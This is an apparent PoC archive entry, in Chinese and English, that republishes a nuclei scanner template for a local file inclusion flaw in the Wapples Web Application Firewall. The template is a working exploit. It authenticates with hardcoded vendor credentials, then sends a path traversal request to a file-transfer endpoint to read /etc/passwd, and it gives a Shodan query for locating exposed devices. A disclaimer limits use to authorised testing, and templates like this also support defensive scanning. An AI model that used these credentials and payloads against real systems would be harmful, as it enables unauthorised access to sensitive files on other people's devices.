---
title: 'wapples-firewall-lfi: Wapples Web Application Firewall - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: pentasecurity
product: Wapples Web Application Firewall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wapples-firewall-lfi.yaml
biupoc_url: https://poc.biu.life/ti/-q6v4ui8ZpnydMz2y50IzNpq0NqqLLbMg4JgAoyTzyhsr2u7Y_srhC9dZxzvZuhS6dlvRs7PPPhwb-yoyLmt4ar_oCYuZiWmFN3ZNZaCPyRgdhmR2B9sAQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/wapples-firewall-lfi.yaml
- https://medium.com/@_sadshade/wapples-web-application-firewall-multiple-vulnerabilities-35bdee52c8fb
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.0
- https://s4e.io/tools/wapples-web-application-firewall-hardcoded-credentials-cve-2022-35413
- https://vulners.com/nuclei/NUCLEI:CVE-2022-35413
---

# wapples-firewall-lfi: Wapples Web Application Firewall - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-q6v4ui8ZpnydMz2y50IzNpq0NqqLLbMg4JgAoyTzyhsr2u7Y_srhC9dZxzvZuhS6dlvRs7PPPhwb-yoyLmt4ar_oCYuZiWmFN3ZNZaCPyRgdhmR2B9sAQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wapples Web Application Firewall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wapples Web Application Firewall is vulnerable to local file inclusion.

## PoC

```yaml
id: wapples-firewall-lfi

info:
  name: Wapples Web Application Firewall - Local File Inclusion
  author: For3stCo1d
  severity: high
  description: Wapples Web Application Firewall is vulnerable to local file inclusion.
  reference:
    - https://medium.com/@_sadshade/wapples-web-application-firewall-multiple-vulnerabilities-35bdee52c8fb
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
    cpe: cpe:2.3:a:pentasecurity:wapples:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.title:"Intelligent WAPPLES"
    product: wapples
    vendor: pentasecurity
  tags: wapples,firewall,lfi,authenticated,vuln

http:
  - raw:
      - |
        POST /webapi/auth HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        id={{username}}&password={{password}}
      - |
        GET /webapi/file/transfer?name=/../../../../../../../../etc/passwd&type=db_backup HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    attack: pitchfork
    payloads:
      username:
        - systemi
      password:
        - db/wp.no1
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"
# digest: 4b0a00483046022100bc9ec4a95f6e9aefca0d661110380db8937f16767c9484b5913780945d1820020221009a55d64908eb3c95a86fd374969da35dedc92fbeaf2473cb4c8004eb702b52de:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wapples-firewall-lfi-wapples-web-application-firewall-local-file-inclusion.yaml`](../../pocs/2025/2025_wapples-firewall-lfi-wapples-web-application-firewall-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wapples-firewall-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/wapples-firewall-lfi.yaml
- https://medium.com/@_sadshade/wapples-web-application-firewall-multiple-vulnerabilities-35bdee52c8fb
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.2.0
- https://s4e.io/tools/wapples-web-application-firewall-hardcoded-credentials-cve-2022-35413
- https://vulners.com/nuclei/NUCLEI:CVE-2022-35413
